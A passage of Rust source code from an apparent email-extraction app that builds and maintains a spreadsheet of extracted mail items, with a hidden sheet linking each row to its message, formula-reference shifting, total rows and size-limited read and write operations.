//! A virtual mailbox's spreadsheet. The visible sheet has its headers in
//! row 1, one data row per extracted item, and below them an optional
//! block of summary rows that starts at the row whose first cell is
//! `TOTAL`. A hidden `_MailLinks` sheet records which mail and attachment
//! each data row came from; it is what makes an append happen exactly once
//! and what a click on a row resolves through.
//!
//! `Workbook` is `!Send`, so the coordinator thread owns every
//! [`MailboxBook`] and other threads see a [`SendWorkbook`] copy.
use super::{
    templates::{clip_bytes, QueryTemplateId, INVOICE_VAT_TREATMENTS, VAT_TREATMENT_COLUMN},
    SmartMailboxConfig,
};
use makepad_app_sheets::{
    formula::{col_letters, parse_a1},
    sheet::{CellFormat, CellHyperlink, NumFormat, Pos, Sheet, Workbook},
    xlsx::{self, WorkbookMeta},
};
use std::path::{Path, PathBuf};

pub const LINKS_SHEET: &str = "_MailLinks";
pub const TOTAL_LABEL: &str = "TOTAL";
/// The columns a sheet gets when a row arrives before any headers.
pub const DEFAULT_COLUMNS: [&str; 10] = ["Date", "Vendor", "Description", "Currency", "Amount", "Tax", "Total", "Notes", "Email", "Attachment"];
pub const EMAIL_COLUMN: &str = "Email";
pub const ATTACHMENT_COLUMN: &str = "Attachment";
/// The longest text a tool may put in one cell.
pub const MAX_CELL_CHARS: usize = 2_000;
pub const MAX_READ_CELLS: usize = 400;
pub const MAX_READ_BYTES: usize = 8_000;
pub const MAX_SET_RANGE_CELLS: usize = 200;
/// A tool may address this many columns and this many rows below the data.
const MAX_TOOL_COLUMNS: usize = 256;
const MAX_ROWS_BELOW_DATA: usize = 1_000;
const LINK_HEADERS: [&str; 8] = ["row_num", "msg_key", "thread_id", "attachment_id", "attachment_name", "local_pdf_path", "email_subject", "reason"];

#[derive(Clone, Debug)]
pub struct SendCell {
    pub pos: Pos,
    pub input: String,
    pub format: CellFormat,
    pub hyperlink: Option<CellHyperlink>,
}

#[derive(Clone, Debug)]
pub struct SendSheet {
    pub name: String,
    pub hidden: bool,
    pub col_widths: Vec<(usize, f64)>,
    pub cells: Vec<SendCell>,
}

/// A workbook as plain data that may cross threads.
#[derive(Clone, Debug)]
pub struct SendWorkbook {
    pub sheets: Vec<SendSheet>,
    pub active: usize,
}

impl SendWorkbook {
    pub fn from_workbook(wb: &Workbook) -> Self {
        let sheets = wb
            .sheets
            .iter()
            .map(|sheet| {
                let mut cells: Vec<SendCell> = sheet
                    .cells_iter()
                    .filter(|(_, cell)| !cell.input.is_empty() || !cell.format.is_default() || cell.hyperlink.is_some())
                    .map(|(pos, cell)| SendCell { pos, input: cell.input.clone(), format: cell.format.clone(), hyperlink: cell.hyperlink.clone() })
                    .collect();
                cells.sort_by_key(|cell| cell.pos);
                let mut col_widths: Vec<(usize, f64)> = sheet.col_widths.iter().map(|(col, width)| (*col, *width)).collect();
                col_widths.sort_by_key(|(col, _)| *col);
                SendSheet { name: sheet.name.clone(), hidden: sheet.hidden, col_widths, cells }
            })
            .collect();
        Self { sheets, active: wb.active }
    }

    /// The workbook again, with every formula evaluated.
    pub fn into_workbook(self) -> Workbook {
        let mut wb = Workbook::default();
        if !self.sheets.is_empty() {
            wb.sheets = self
                .sheets
                .into_iter()
                .map(|sent| {
                    let mut sheet = Sheet::new(sent.name);
                    sheet.hidden = sent.hidden;
                    sheet.col_widths = sent.col_widths.into_iter().collect();
                    for cell in sent.cells {
                        sheet.set_cell_raw(cell.pos, &cell.input, cell.format, cell.hyperlink);
                    }
                    sheet
                })
                .collect();
        }
        wb.active = self.active.min(wb.sheets.len() - 1);
        wb.recalc_all();
        wb
    }
}

/// One record of the hidden `_MailLinks` sheet: where a data row came from.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MailRowLink {
    pub row_1based: usize,
    pub msg_key: String,
    pub thread_id: String,
    pub attachment_id: String,
    pub attachment_name: String,
    pub local_pdf_path: String,
    pub email_subject: String,
    pub reason: String,
}

/// The mailbox's definition as the workbook itself carries it (row 1 of `_MailLinks`).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct BookMeta {
    pub mailbox_id: String,
    pub date_from: String,
    pub date_to: String,
    pub prompt: String,
    pub template_id: QueryTemplateId,
    pub parallel_gpus: bool,
    pub system_prompt: String,
}

impl BookMeta {
    pub fn of(config: &SmartMailboxConfig) -> Self {
        let (date_from, date_to) = config.date_range.to_iso_strings();
        // A spreadsheet file holds no control characters but line breaks and tabs.
        let storable = |text: &str| text.chars().filter(|c| !c.is_control() || *c == '\n' || *c == '\t').collect::<String>();
        Self {
            mailbox_id: config.id.clone(),
            date_from,
            date_to,
            prompt: storable(&config.prompt),
            template_id: config.template_id,
            parallel_gpus: config.parallel_gpus,
            system_prompt: storable(&config.system_prompt),
        }
    }
}

/// The message a Stage 2 job works on, as the sheet needs it.
#[derive(Clone, Copy, Debug)]
pub struct RowSource<'a> {
    pub msg_key: &'a str,
    pub thread_id: &'a str,
    pub subject: &'a str,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct AppendOutcome {
    pub row_1based: usize,
    /// For example `A5:N5`.
    pub range: String,
    /// False when the row was there already and nothing was added.
    pub appended: bool,
}

pub struct MailboxBook {
    workbook: Workbook,
    meta: BookMeta,
    links: Vec<MailRowLink>,
    rev: u64,
    saved_rev: u64,
}

/// The cell input that shows `text` as text. The sheet reads typed text
/// that looks like a number, a boolean or a formula as one; those are
/// written as a string formula instead.
pub fn text_input(text: &str) -> String {
    let t = text.trim();
    let numeric = |t: &str| t.parse::<f64>().is_ok_and(f64::is_finite);
    let coerced = numeric(t) || t.strip_suffix('%').is_some_and(|p| numeric(p.trim())) || t.eq_ignore_ascii_case("true") || t.eq_ignore_ascii_case("false");
    if coerced || text.starts_with('=') {
        format!("=\"{}\"", text.replace('"', "\"\""))
    } else {
        text.to_owned()
    }
}

/// Text fit for one cell: no control characters, at most [`MAX_CELL_CHARS`].
fn clean_cell(text: &str) -> String {
    text.chars().map(|c| if c == '\n' || c == '\t' || c == '\r' { ' ' } else { c }).filter(|c| !c.is_control()).take(MAX_CELL_CHARS).collect::<String>().trim().to_owned()
}

/// A number as the model may write it ("€ 1.234,56", "1,234.56", "121.00")
/// in the plain form the sheet reads, or `None` when it is no number.
fn plain_number(text: &str) -> Option<String> {
    let mut t: String = text.chars().filter(|c| !c.is_whitespace() && !"€$£".contains(*c)).collect();
    for code in ["EUR", "USD", "GBP"] {
        t = t.replace(code, "");
    }
    match (t.rfind(','), t.rfind('.')) {
        (Some(comma), Some(dot)) if comma > dot => t = t.replace('.', "").replace(',', "."),
        (Some(_), Some(_)) => t = t.replace(',', ""),
        (Some(comma), None) if t.matches(',').count() == 1 => {
            // One comma and no dot: a decimal comma ("12,5", "0,125"),
            // unless it reads as one group of thousands ("1,234").
            let (whole, fraction) = (t[..comma].trim_start_matches('-'), &t[comma + 1..]);
            let thousands = fraction.len() == 3 && (1..=3).contains(&whole.len()) && !whole.starts_with('0');
            t = t.replace(',', if thousands { "" } else { "." });
        }
        (Some(_), None) => t = t.replace(',', ""),
        _ => {}
    }
    let plain = !t.is_empty() && t.chars().all(|c| c.is_ascii_digit() || c == '.' || c == '-') && t.parse::<f64>().is_ok_and(f64::is_finite);
    plain.then_some(t)
}

/// The input for a data cell of a column with number format `num`.
fn data_input(text: &str, num: NumFormat) -> String {
    let text = clean_cell(text);
    if text.is_empty() {
        return text;
    }
    match num {
        NumFormat::General => {
            // An identifier that happens to be digits keeps its spelling: a
            // leading zero or sign, more digits than a number holds, an exponent.
            let digits = text.chars().filter(char::is_ascii_digit).count();
            let odd_number = text.parse::<f64>().is_ok()
                && (digits > 15 || text.starts_with('+') || text.contains(['e', 'E']) || (text.starts_with('0') && text.len() > 1 && !text.starts_with("0.")));
            // So does what the sheet would read as a boolean or a percentage.
            let numeric = |t: &str| t.parse::<f64>().is_ok_and(f64::is_finite);
            let coerced = text.eq_ignore_ascii_case("true") || text.eq_ignore_ascii_case("false") || text.strip_suffix('%').is_some_and(|p| numeric(p.trim()));
            if odd_number || coerced || text.starts_with('=') {
                format!("=\"{}\"", text.replace('"', "\"\""))
            } else {
                text
            }
        }
        NumFormat::IsoDate => {
            let b = text.as_bytes();
            let iso = b.len() == 10 && b[4] == b'-' && b[7] == b'-' && b.iter().enumerate().all(|(i, c)| i == 4 || i == 7 || c.is_ascii_digit());
            if iso {
                text
            } else {
                text_input(&text)
            }
        }
        _ => plain_number(&text).unwrap_or_else(|| text_input(&text)),
    }
}

pub fn parse_num_format(name: &str) -> Option<NumFormat> {
    Some(match name.trim().to_ascii_lowercase().as_str() {
        "general" | "text" => NumFormat::General,
        "fixed2" | "number" => NumFormat::Fixed2,
        "thousands" => NumFormat::Thousands,
        "percent" => NumFormat::Percent,
        "currency_usd" => NumFormat::CurrencyUsd,
        "currency_eur" => NumFormat::CurrencyEur,
        "currency_gbp" => NumFormat::CurrencyGbp,
        "iso_date" | "date" => NumFormat::IsoDate,
        _ => return None,
    })
}

/// A sheet name every spreadsheet program takes.
fn sheet_name(raw: &str) -> String {
    let name: String = raw.chars().map(|c| if r"[]:*?/\'".contains(c) || c.is_control() { ' ' } else { c }).collect();
    let name: String = name.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(31).collect();
    if name.is_empty() || name.eq_ignore_ascii_case(LINKS_SHEET) {
        "Sheet1".to_owned()
    } else {
        name
    }
}

fn column_width(header: &str, num: NumFormat) -> f64 {
    let lower = header.to_ascii_lowercase();
    if lower.contains("description") || lower.contains("items") || lower.contains("notes") || lower.contains("route") {
        260.0
    } else if lower.contains("vendor") || lower.contains("merchant") || lower.contains("provider") || lower.contains("service") || lower == "attachment" {
        180.0
    } else if num != NumFormat::General || lower == "email" || lower.contains("currency") || lower.contains("country") {
        90.0
    } else {
        130.0
    }
}

/// A `file://` URL of a local path.
fn file_url(path: &str) -> String {
    let path = path.replace('\\', "/");
    let encoded: Vec<String> = path.split('/').map(crate::gmail::encoding::percent_encode).collect();
    let joined = encoded.join("/");
    if joined.starts_with('/') {
        format!("file://{joined}")
    } else {
        format!("file:///{joined}")
    }
}

pub fn gmail_url(msg_key: &str) -> String {
    format!("https://mail.google.com/mail/u/0/#all/{}", crate::gmail::encoding::percent_encode(msg_key))
}

enum Token {
    Text(String),
    /// A cell reference of this sheet: its column part (with any `$`), whether its row is absolute, its row.
    Ref(String, bool, usize),
}

fn cell_ref_token(word: &str) -> Option<Token> {
    let rest = word.strip_prefix('$').unwrap_or(word);
    let letters = rest.chars().take_while(char::is_ascii_alphabetic).count();
    let (abs_row, digits) = match rest[letters..].strip_prefix('$') {
        Some(digits) => (true, digits),
        None => (false, &rest[letters..]),
    };
    if !(1..=3).contains(&letters) || digits.is_empty() || !digits.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let row = digits.parse().ok().filter(|row| *row >= 1)?;
    Some(Token::Ref(word[..word.len() - digits.len() - abs_row as usize].to_owned(), abs_row, row))
}

fn tokenize(formula: &str) -> Vec<Token> {
    let chars: Vec<char> = formula.chars().collect();
    let word_char = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '$' || c == '.';
    let mut tokens = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        let start = i;
        if c == '"' || c == '\'' {
            // A string, or a quoted sheet name: copied as it is.
            i += 1;
            while i < chars.len() {
                if chars[i] == c {
                    if chars.get(i + 1) == Some(&c) {
                        i += 1;
                    } else {
                        break;
                    }
                }
                i += 1;
            }
            i = (i + 1).min(chars.len());
        } else if c.is_ascii_digit() || (c == '.' && chars.get(i + 1).is_some_and(char::is_ascii_digit)) {
            while i < chars.len() && (chars[i].is_ascii_digit() || chars[i] == '.') {
                i += 1;
            }
            if matches!(chars.get(i), Some('e' | 'E')) {
                let sign = matches!(chars.get(i + 1), Some('+' | '-')) as usize;
                if chars.get(i + 1 + sign).is_some_and(char::is_ascii_digit) {
                    i += 1 + sign;
                    while i < chars.len() && chars[i].is_ascii_digit() {
                        i += 1;
                    }
                }
            }
        } else if c.is_ascii_alphabetic() || c == '_' || c == '$' {
            while i < chars.len() && word_char(chars[i]) {
                i += 1;
            }
            let word: String = chars[start..i].iter().collect();
            if chars.get(i) != Some(&'(') && chars.get(i) != Some(&'!') {
                if let Some(token) = cell_ref_token(&word) {
                    tokens.push(token);
                    continue;
                }
            }
        } else {
            i += 1;
        }
        // What follows a sheet qualifier belongs to that sheet: keep it as text.
        if chars.get(i) == Some(&'!') {
            i += 1;
            while i < chars.len() && (word_char(chars[i]) || chars[i] == ':') {
                i += 1;
            }
        }
        tokens.push(Token::Text(chars[start..i].iter().collect()));
    }
    tokens
}

/// `input` after a row was inserted at `insert_row` (1-based) below the
/// data: references to that row and below move down by one, and a range
/// that ended on the last data row now includes the new row.
fn shift_refs(input: &str, insert_row: usize) -> String {
    let Some(formula) = input.strip_prefix('=') else {
        return input.to_owned();
    };
    let mut tokens = tokenize(formula);
    let mut i = 0;
    while i < tokens.len() {
        let is_range = matches!((&tokens[i], tokens.get(i + 1), tokens.get(i + 2)), (Token::Ref(..), Some(Token::Text(colon)), Some(Token::Ref(..))) if colon == ":");
        if is_range {
            let first = match &tokens[i] {
                Token::Ref(_, _, row) => *row,
                Token::Text(_) => 0,
            };
            let extend = matches!(&tokens[i + 2], Token::Ref(_, _, last) if *last + 1 == insert_row && first <= *last);
            for at in [i, i + 2] {
                if let Token::Ref(_, _, row) = &mut tokens[at] {
                    if *row >= insert_row || (extend && at == i + 2) {
                        *row += 1;
                    }
                }
            }
            i += 3;
        } else {
            if let Token::Ref(_, _, row) = &mut tokens[i] {
                if *row >= insert_row {
                    *row += 1;
                }
            }
            i += 1;
        }
    }
    let mut out = String::with_capacity(input.len() + 2);
    out.push('=');
    for token in tokens {
        match token {
            Token::Text(text) => out.push_str(&text),
            Token::Ref(column, abs_row, row) => {
                out.push_str(&column);
                if abs_row {
                    out.push('$');
                }
                out.push_str(&row.to_string());
            }
        }
    }
    out
}

impl MailboxBook {
    /// A new workbook for `config`: with the template's headers, formats and
    /// managed total rows when the template has columns, blank otherwise.
    pub fn create(config: &SmartMailboxConfig) -> Self {
        let mut workbook = Workbook::default();
        workbook.rename_sheet(0, &sheet_name(&config.name));
        workbook.ensure_hidden_sheet(LINKS_SHEET);
        let mut book = Self { workbook, meta: BookMeta::of(config), links: Vec::new(), rev: 1, saved_rev: 0 };
        let template = config.template_id.template();
        if !template.default_columns.is_empty() {
            let formats: Vec<(String, NumFormat)> = template.default_column_formats.iter().map(|(name, num)| ((*name).to_owned(), *num)).collect();
            let columns: Vec<String> = template.default_columns.iter().map(|name| (*name).to_owned()).collect();
            book.write_headers(&columns, &formats);
            if !template.summary_columns.is_empty() {
                let bold = CellFormat { bold: true, ..Default::default() };
                book.main_mut().set_cell_raw((1, 0), TOTAL_LABEL, bold, None);
                if let (Some(treatment_col), true) = (book.column_named(VAT_TREATMENT_COLUMN), config.template_id == QueryTemplateId::Invoices) {
                    for (i, treatment) in INVOICE_VAT_TREATMENTS.iter().enumerate() {
                        book.main_mut().set_cell_raw((2 + i, treatment_col), &text_input(treatment), CellFormat::default(), None);
                    }
                }
                book.refresh_managed_totals();
            }
        }
        book.write_links_sheet();
        book.workbook.recalc_all();
        book
    }

    /// Read a mailbox's workbook from disk. A workbook without the hidden
    /// sheet (someone replaced the file) is taken as it is, with no links.
    pub fn load(path: &Path, mailbox_id: &str) -> Result<Self, String> {
        let (workbook, _) = xlsx::load_workbook(path).map_err(|error| format!("{}: {error}", path.display()))?;
        let mut book = Self { workbook, meta: BookMeta { mailbox_id: mailbox_id.to_owned(), ..Default::default() }, links: Vec::new(), rev: 1, saved_rev: 1 };
        if book.workbook.sheets.iter().all(|sheet| sheet.name.eq_ignore_ascii_case(LINKS_SHEET)) {
            book.workbook.sheets.insert(0, Sheet::new("Sheet1"));
        }
        let Some(links) = book.workbook.sheet_by_name(LINKS_SHEET) else {
            book.workbook.ensure_hidden_sheet(LINKS_SHEET);
            book.write_links_sheet();
            book.rev += 1;
            return Ok(book);
        };
        let columns = links.used_range().map_or(0, |(_, (_, last_col))| last_col + 1);
        for col in 1..columns {
            let cell = links.display((0, col));
            let Some((key, value)) = cell.split_once('=') else {
                continue;
            };
            match key {
                "date_from" => book.meta.date_from = value.to_owned(),
                "date_to" => book.meta.date_to = value.to_owned(),
                "prompt" => book.meta.prompt = value.to_owned(),
                "template_id" => book.meta.template_id = QueryTemplateId::from_str_lossy(value),
                "parallel_gpus" => book.meta.parallel_gpus = value == "1",
                "system_prompt" => book.meta.system_prompt = value.to_owned(),
                _ => {}
            }
        }
        let rows = links.used_range().map_or(0, |(_, (last_row, _))| last_row + 1);
        for row in 2..rows {
            let cell = |col: usize| links.display((row, col));
            let (Ok(row_1based), msg_key) = (cell(0).trim().parse::<usize>(), cell(1)) else {
                continue;
            };
            if row_1based < 2 || msg_key.is_empty() {
                continue;
            }
            book.links.push(MailRowLink { row_1based, msg_key, thread_id: cell(2), attachment_id: cell(3), attachment_name: cell(4), local_pdf_path: cell(5), email_subject: cell(6), reason: cell(7) });
        }
        book.workbook.active = book.main_index();
        Ok(book)
    }

    /// Write the workbook when it changed since the last save: whole or not
    /// at all, readable by this user only. Returns whether it wrote.
    pub fn save(&mut self, path: &Path) -> Result<bool, String> {
        if self.rev == self.saved_rev {
            return Ok(false);
        }
        if let Some(parent) = path.parent() {
            crate::credentials::private_dir(parent)?;
        }
        let meta = WorkbookMeta {
            title: self.main().name.clone(),
            subject: clip_bytes(&self.meta.prompt, 240).to_owned(),
            creator: "Makepad Mail".to_owned(),
            description: format!("Extracted from mail {}..{}", self.meta.date_from, self.meta.date_to),
        };
        // Owner-only from its first byte: never readable by others, not even until a later chmod.
        let bytes = xlsx::write_workbook_bytes(&self.workbook, &meta).map_err(|error| format!("{}: {error}", path.display()))?;
        crate::credentials::write_private_atomic(path, &bytes).map_err(|error| format!("{}: {error}", path.display()))?;
        self.saved_rev = self.rev;
        Ok(true)
    }

    pub fn is_dirty(&self) -> bool {
        self.rev != self.saved_rev
    }
    pub fn meta(&self) -> &BookMeta {
        &self.meta
    }
    pub fn links(&self) -> &[MailRowLink] {
        &self.links
    }
    pub fn workbook(&self) -> &Workbook {
        &self.workbook
    }
    pub fn to_send(&self) -> SendWorkbook {
        SendWorkbook::from_workbook(&self.workbook)
    }

    /// Carry the mailbox's current definition into the workbook.
    pub fn sync_meta(&mut self, config: &SmartMailboxConfig) {
        let meta = BookMeta::of(config);
        if meta != self.meta {
            self.meta = meta;
            self.write_links_sheet();
            self.rev += 1;
        }
    }

    /// A mailbox's spreadsheet as a person edited it, with the scanner's
    /// records of its rows: for the save the window makes itself when the
    /// app closes and the scanner's thread may not get to it.
    pub fn from_user(config: &SmartMailboxConfig, links: Vec<MailRowLink>, sent: SendWorkbook) -> Self {
        let mut book = Self { workbook: Workbook::default(), meta: BookMeta::of(config), links, rev: 0, saved_rev: 0 };
        book.replace_from_user(sent);
        book
    }

    /// Take the cells a person edited. The hidden sheet stays the scanner's own.
    pub fn replace_from_user(&mut self, sent: SendWorkbook) {
        let mut workbook = sent.into_workbook();
        workbook.sheets.retain(|sheet| !sheet.name.eq_ignore_ascii_case(LINKS_SHEET));
        if workbook.sheets.is_empty() {
            workbook.sheets.push(Sheet::new("Sheet1"));
        }
        workbook.active = workbook.active.min(workbook.sheets.len() - 1);
        workbook.ensure_hidden_sheet(LINKS_SHEET);
        self.workbook = workbook;
        self.write_links_sheet();
        self.workbook.recalc_all();
        self.rev += 1;
    }

    fn main_index(&self) -> usize {
        self.workbook.sheets.iter().position(|sheet| !sheet.name.eq_ignore_ascii_case(LINKS_SHEET)).unwrap_or(0)
    }
    fn main(&self) -> &Sheet {
        &self.workbook.sheets[self.main_index()]
    }
    fn main_mut(&mut self) -> &mut Sheet {
        let index = self.main_index();
        &mut self.workbook.sheets[index]
    }

    fn write_links_sheet(&mut self) {
        let Some(index) = self.workbook.sheet_index(LINKS_SHEET) else {
            return;
        };
        let mut sheet = Sheet::new(LINKS_SHEET);
        sheet.hidden = true;
        let meta = &self.meta;
        let cells = [
            "__meta__".to_owned(),
            "version=1".to_owned(),
            format!("mailbox_id={}", meta.mailbox_id),
            format!("date_from={}", meta.date_from),
            format!("date_to={}", meta.date_to),
            format!("prompt={}", meta.prompt),
            format!("template_id={}", meta.template_id.as_str()),
            format!("parallel_gpus={}", meta.parallel_gpus as u8),
            format!("system_prompt={}", meta.system_prompt),
        ];
        for (col, cell) in cells.iter().enumerate() {
            sheet.set_cell_raw((0, col), cell, CellFormat::default(), None);
        }
        for (col, header) in LINK_HEADERS.iter().enumerate() {
            sheet.set_cell_raw((1, col), header, CellFormat::default(), None);
        }
        for (i, link) in self.links.iter().enumerate() {
            Self::write_link_row(&mut sheet, 2 + i, link);
        }
        self.workbook.sheets[index] = sheet;
    }

    fn write_link_row(sheet: &mut Sheet, row: usize, link: &MailRowLink) {
        sheet.set_cell_raw((row, 0), &link.row_1based.to_string(), CellFormat::default(), None);
        let texts = [&link.msg_key, &link.thread_id, &link.attachment_id, &link.attachment_name, &link.local_pdf_path, &link.email_subject, &link.reason];
        for (i, text) in texts.iter().enumerate() {
            sheet.set_cell_raw((row, 1 + i), &text_input(text), CellFormat::default(), None);
        }
    }

    // --- layout ---

    /// The headers of row 1, up to the last one that is set.
    pub fn headers(&self) -> Vec<String> {
        let sheet = self.main();
        let last = sheet.cells_iter().filter(|((row, _), cell)| *row == 0 && !cell.input.is_empty()).map(|((_, col), _)| col).max();
        last.map_or(Vec::new(), |last| (0..=last).map(|col| sheet.display((0, col))).collect())
    }
    pub fn header_row_initialized(&self) -> bool {
        !self.headers().is_empty()
    }
    fn column_named(&self, name: &str) -> Option<usize> {
        self.headers().iter().position(|header| header.trim().eq_ignore_ascii_case(name))
    }
    fn column_format(&self, col: usize, header: &str) -> NumFormat {
        let stored = self.main().format((0, col)).num;
        if stored != NumFormat::General {
            return stored;
        }
        let template = self.meta.template_id.template();
        template.default_column_formats.iter().find(|(name, _)| name.eq_ignore_ascii_case(header.trim())).map_or(NumFormat::General, |(_, num)| *num)
    }

    /// The 0-based row of the `TOTAL` label, where the summary block starts.
    pub fn total_row(&self) -> Option<usize> {
        let sheet = self.main();
        sheet.cells_iter().filter(|((row, col), cell)| *row >= 1 && *col == 0 && cell.input.trim().eq_ignore_ascii_case(TOTAL_LABEL)).map(|((row, _), _)| row).min()
    }
    /// Whether the summary block is the template's own, kept up to date here.
    pub fn has_managed_totals_row(&self) -> bool {
        !self.meta.template_id.template().summary_columns.is_empty() && self.total_row().is_some()
    }
    /// The 0-based row where the next data row goes: above the summary
    /// block, else below the last linked row, else below everything.
    fn insert_row_index(&self) -> usize {
        if let Some(total) = self.total_row() {
            return total;
        }
        if let Some(last) = self.links.iter().map(|link| link.row_1based).max() {
            return last;
        }
        self.main().used_range().map_or(1, |(_, (last_row, _))| last_row + 1).max(1)
    }
    pub fn data_row_count(&self) -> usize {
        self.insert_row_index() - 1
    }
    fn row_owner(&self, row_1based: usize) -> Option<&str> {
        self.links.iter().find(|link| link.row_1based == row_1based).map(|link| link.msg_key.as_str())
    }
    /// The row a message (and attachment) already has, if any. A row
    /// without an attachment id stands for the whole message.
    pub fn existing_row(&self, msg_key: &str, attachment_id: &str) -> Option<usize> {
        self.links.iter().find(|link| link.msg_key == msg_key && (attachment_id.is_empty() || link.attachment_id == attachment_id)).map(|link| link.row_1based)
    }
    pub fn rows_of(&self, msg_key: &str) -> usize {
        self.links.iter().filter(|link| link.msg_key == msg_key).count()
    }

    /// Set the template's sum formulas over the data rows as they are now.
    fn refresh_managed_totals(&mut self) {
        let template = self.meta.template_id.template();
        let (Some(total), false) = (self.total_row(), template.summary_columns.is_empty()) else {
            return;
        };
        // The labels below are read as they show.
        self.workbook.recalc_all();
        let headers = self.headers();
        let last_data = total; // 1-based number of the last data row
        let treatment_col = headers.iter().position(|header| header.eq_ignore_ascii_case(VAT_TREATMENT_COLUMN));
        let bold = |num| CellFormat { bold: true, num, ..Default::default() };
        for name in template.summary_columns {
            let Some(col) = headers.iter().position(|header| header.eq_ignore_ascii_case(name)) else {
                continue;
            };
            let letter = col_letters(col);
            let num = self.column_format(col, name);
            let sum = if last_data >= 2 { format!("=SUM({letter}2:{letter}{last_data})") } else { "0".to_owned() };
            self.main_mut().set_cell_raw((total, col), &sum, bold(num), None);
            let Some(treatment_col) = treatment_col else {
                continue;
            };
            let key = col_letters(treatment_col);
            for row in total + 1..=total + INVOICE_VAT_TREATMENTS.len() {
                let label = self.main().display((row, treatment_col));
                if !INVOICE_VAT_TREATMENTS.contains(&label.as_str()) {
                    break;
                }
                let sum = if last_data >= 2 {
                    format!("=SUMIF(${key}$2:${key}${last_data},\"{label}\",${letter}$2:${letter}${last_data})")
                } else {
                    "0".to_owned()
                };
                self.main_mut().set_cell_raw((row, col), &sum, CellFormat { num, ..Default::default() }, None);
            }
        }
    }

    fn write_headers(&mut self, columns: &[String], formats: &[(String, NumFormat)]) {
        for (col, name) in columns.iter().enumerate() {
            let num = formats.iter().find(|(column, _)| column.eq_ignore_ascii_case(name)).map_or(NumFormat::General, |(_, num)| *num);
            let sheet = self.main_mut();
            sheet.set_cell_raw((0, col), &text_input(name), CellFormat { bold: true, num, ..Default::default() }, None);
            sheet.col_widths.insert(col, column_width(name, num));
        }
        self.workbook.recalc_all();
    }

    /// Make room for one row at `at` (0-based): everything from there down
    /// moves one row, and formulas follow the data (see [`shift_refs`]).
    fn insert_row(&mut self, at: usize) {
        let sheet = self.main_mut();
        let mut moved = Vec::new();
        let mut rewritten = Vec::new();
        for ((row, col), cell) in sheet.cells_iter() {
            if row >= at {
                if !cell.input.is_empty() || !cell.format.is_default() || cell.hyperlink.is_some() {
                    moved.push(((row, col), cell.input.clone(), cell.format.clone(), cell.hyperlink.clone()));
                }
            } else if cell.input.starts_with('=') {
                let shifted = shift_refs(&cell.input, at + 1);
                if shifted != cell.input {
                    rewritten.push(((row, col), shifted, cell.format.clone(), cell.hyperlink.clone()));
                }
            }
        }
        for (pos, ..) in &moved {
            sheet.set_cell_raw(*pos, "", CellFormat::default(), None);
        }
        for ((row, col), input, format, link) in moved {
            sheet.set_cell_raw((row + 1, col), &shift_refs(&input, at + 1), format, link);
        }
        for (pos, input, format, link) in rewritten {
            sheet.set_cell_raw(pos, &input, format, link);
        }
    }

    // --- the tools' operations ---

    pub fn summary(&self, date_label: &str) -> String {
        let headers = self.headers();
        let sheet = self.main();
        let used = sheet.used_range().map_or("empty".to_owned(), |((r0, c0), (r1, c1))| format!("{}{}:{}{}", col_letters(c0), r0 + 1, col_letters(c1), r1 + 1));
        let total = self.total_row().map_or("none".to_owned(), |row| format!("row {}{}", row + 1, if self.has_managed_totals_row() { " (maintained automatically)" } else { "" }));
        let link_columns: Vec<String> =
            [EMAIL_COLUMN, ATTACHMENT_COLUMN].iter().filter_map(|name| self.column_named(name).map(|col| format!("{name} = column {}", col_letters(col)))).collect();
        format!(
            "Sheet: {}\nDate range: {}\nRow 1 headers: {}\nData rows: {} (rows 2..{})\nUsed range: {used}\nTOTAL row: {total}\nLink columns: {}",
            sheet.name,
            if date_label.is_empty() { "any date" } else { date_label },
            if headers.is_empty() { "(none yet)".to_owned() } else { headers.join(" | ") },
            self.data_row_count(),
            self.data_row_count() + 1,
            if link_columns.is_empty() { "none".to_owned() } else { link_columns.join(", ") },
        )
    }

    fn parse_range(range: &str) -> Result<(Pos, Pos), String> {
        let range = range.trim();
        if range.contains('!') {
            return Err(format!("Only the data sheet can be addressed, without a sheet name; {LINKS_SHEET} is not accessible."));
        }
        let cell = |text: &str| parse_a1(text.trim()).map(|at| (at.row, at.col)).ok_or_else(|| format!("{text:?} is not a cell like A1"));
        let (from, to) = match range.split_once(':') {
            Some((from, to)) => (cell(from)?, cell(to)?),
            None => (cell(range)?, cell(range)?),
        };
        Ok(((from.0.min(to.0), from.1.min(to.1)), (from.0.max(to.0), from.1.max(to.1))))
    }

    /// The cells of `range` as tab-separated lines, each led by its row
    /// number; a formula shows as `=SUM(G2:G12) [=> 412.50]`.
    pub fn read_range(&self, range: &str) -> Result<String, String> {
        let ((r0, c0), (r1, c1)) = Self::parse_range(range)?;
        let sheet = self.main();
        let (mut out, mut cells) = (String::new(), 0);
        'rows: for row in r0..=r1 {
            let mut line = format!("{}", row + 1);
            for col in c0..=c1 {
                if cells == MAX_READ_CELLS {
                    out.push_str(&format!("[stopped after {MAX_READ_CELLS} cells; read a smaller range]\n"));
                    break 'rows;
                }
                cells += 1;
                let (input, shown) = (sheet.input((row, col)), sheet.display((row, col)));
                let text = if input.starts_with('=') && !input.starts_with("=\"") { format!("{input} [=> {shown}]") } else { shown };
                line.push('\t');
                line.push_str(&text.replace(['\t', '\n', '\r'], " "));
            }
            if out.len() + line.len() + 1 > MAX_READ_BYTES {
                out.push_str("[stopped at the size limit; read a smaller range]\n");
                break;
            }
            out.push_str(&line);
            out.push('\n');
        }
        Ok(out)
    }

    /// Write row 1. Only a sheet without headers and without data takes it.
    pub fn set_headers(&mut self, columns: &[String], new_sheet_name: Option<&str>, formats: &[(String, String)]) -> Result<String, String> {
        let existing = self.headers();
        if !existing.is_empty() {
            return Err(format!("Headers already initialized: [{}]. Append rows in this column order.", existing.join(", ")));
        }
        if self.data_row_count() > 0 {
            return Err("The sheet already has data rows; its headers cannot be replaced.".to_owned());
        }
        let mut names: Vec<String> = Vec::new();
        for column in columns {
            let name = clean_cell(column).chars().take(60).collect::<String>();
            let link = name.eq_ignore_ascii_case(EMAIL_COLUMN) || name.eq_ignore_ascii_case(ATTACHMENT_COLUMN);
            if !name.is_empty() && !link && !names.iter().any(|other| other.eq_ignore_ascii_case(&name)) {
                names.push(name);
            }
        }
        if names.is_empty() {
            return Err("Give at least one column name.".to_owned());
        }
